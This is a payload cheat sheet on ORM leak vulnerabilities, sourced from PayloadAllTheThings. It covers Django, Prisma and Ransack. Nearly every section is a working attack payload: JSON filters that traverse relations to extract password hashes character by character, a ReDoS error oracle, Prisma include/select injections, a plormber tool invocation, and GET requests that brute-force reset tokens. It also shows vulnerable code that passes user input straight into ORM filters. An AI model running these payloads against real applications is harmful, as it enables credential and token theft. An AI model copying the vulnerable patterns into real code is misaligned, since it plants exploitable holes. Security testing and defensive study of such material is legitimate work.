# ORM Leak — Tips

9 tips, payloads and methodology notes.

## ORM Leak

> An ORM leak vulnerability occurs when sensitive information, such as database structure or user data, is unintentionally exposed due to improper handling of ORM queries. This can happen if the application returns raw error messages, debug information, or allows attackers to manipulate queries in ways that reveal underlying data.

> Source: PayloadAllTheThings

---

## Django (Python)

The following code is a basic example of an ORM querying the database.

```py
users = User.objects.filter(**request.data) serializer = UserSerializer(users, many=True)
```

The problem lies in how the Django ORM uses keyword parameter syntax to build QuerySets. By utilizing the unpack operator (`**`), users can dynamically control the keyword arguments passed to the filter method, allowing them to filter results according to their needs.

> Source: PayloadAllTheThings

---

## Error-based leaking - ReDOS

If Django use MySQL, you can also abuse a ReDOS to force an error when the filter does not properly match the condition.

```json
{"created_by__user__password__regex": "^(?=^pbkdf1).*.*.*.*.*.*.*.*!!!!$"} // => Return something {"created_by__user__password__regex": "^(?=^pbkdf2).*.*.*.*.*.*.*.*!!!!$"} // => Error 500 (Timeout exceeded in regular expression match)
```

> Source: PayloadAllTheThings

---

## Query filter

The attacker can control the column to filter results by. The ORM provides operators for matching parts of a value. These operators can utilize the SQL LIKE condition in generated queries, perform regex matching based on user-controlled patterns, or apply comparison operators such as < and >.

```json
{ "username": "admin", "password__startswith": "p" }
```

Interesting filter to use: * `__startswith` * `__contains` * `__regex`

> Source: PayloadAllTheThings

---

## Many-to-Many

Almost the same thing but you need to filter more. * Get the user IDS: `created_by__departments__employees__user__id` * For each ID, get the username: `created_by__departments__employees__user__username` * Finally, leak their password hash: `created_by__departments__employees__user__password` Use multiple filters in the same request:

```json
{ "created_by__departments__employees__user__username__startswith": "p", "created_by__departments__employees__user__id": 1 }
```

> Source: PayloadAllTheThings

---

## One-to-One

Filtering through user that created an article, and having a password containing the character `p`.

```json
{ "created_by__user__password__contains": "p" }
```

> Source: PayloadAllTheThings

---

## Prisma (Node.JS)

**Tools**: * [elttam/plormber](https://github.com/elttam/plormber) - tool for exploiting ORM Leak time-based vulnerabilities

```ps1
plormber prisma-contains \ --chars '0123456789abcdef' \ --base-query-json '{"query": {PAYLOAD}}' \ --leak-query-json '{"createdBy": {"resetToken": {"startsWith": "{ORM_LEAK}"}}}' \ --contains-payload-json '{"body": {"contains": "{RANDOM_STRING}"}}' \ --verbose-stats \ https://some.vuln.app/articles/time-based;
```

**Example**: Example of an ORM leak in Node.JS with Prisma.

```js
const posts = await prisma.article.findMany({ where: req.query.filter as any // Vulnerable to ORM Leaks })
```

Use the include to return all the fields of user records that have created an article

```json
{ "filter": { "include": { "createdBy": true } } }
```

Select only one field

```json
{ "filter": { "select": { "createdBy": { "select": { "password": true } } } } }
```

> Source: PayloadAllTheThings

---

## Many-to-Many

```json
{ "query": { "createdBy": { "departments": { "some": { "employees": { "some": { "departments": { "some": { "employees": { "some": { "departments": { "some": { "employees": { "some": { "{fieldToLeak}": { "startsWith": "{testStartsWith}" } } } } } } } } } } } } } } } }
```

> Source: PayloadAllTheThings

---

## Ransack (Ruby)

Only in Ransack < `4.0.0`. * Extracting the `reset_password_token` field of a user

```ps1
GET /posts?q[user_reset_password_token_start]=0 -> Empty results page GET /posts?q[user_reset_password_token_start]=1 -> Empty results page GET /posts?q[user_reset_password_token_start]=2 -> Results in page GET /posts?q[user_reset_password_token_start]=2c -> Empty results page GET /posts?q[user_reset_password_token_start]=2f -> Results in page
```

* Target a specific user and extract his `recoveries_key`

```ps1
GET /labs?q[creator_roles_name_cont]=superadmin&q[creator_recoveries_key_start]=0
```

> Source: PayloadAllTheThings
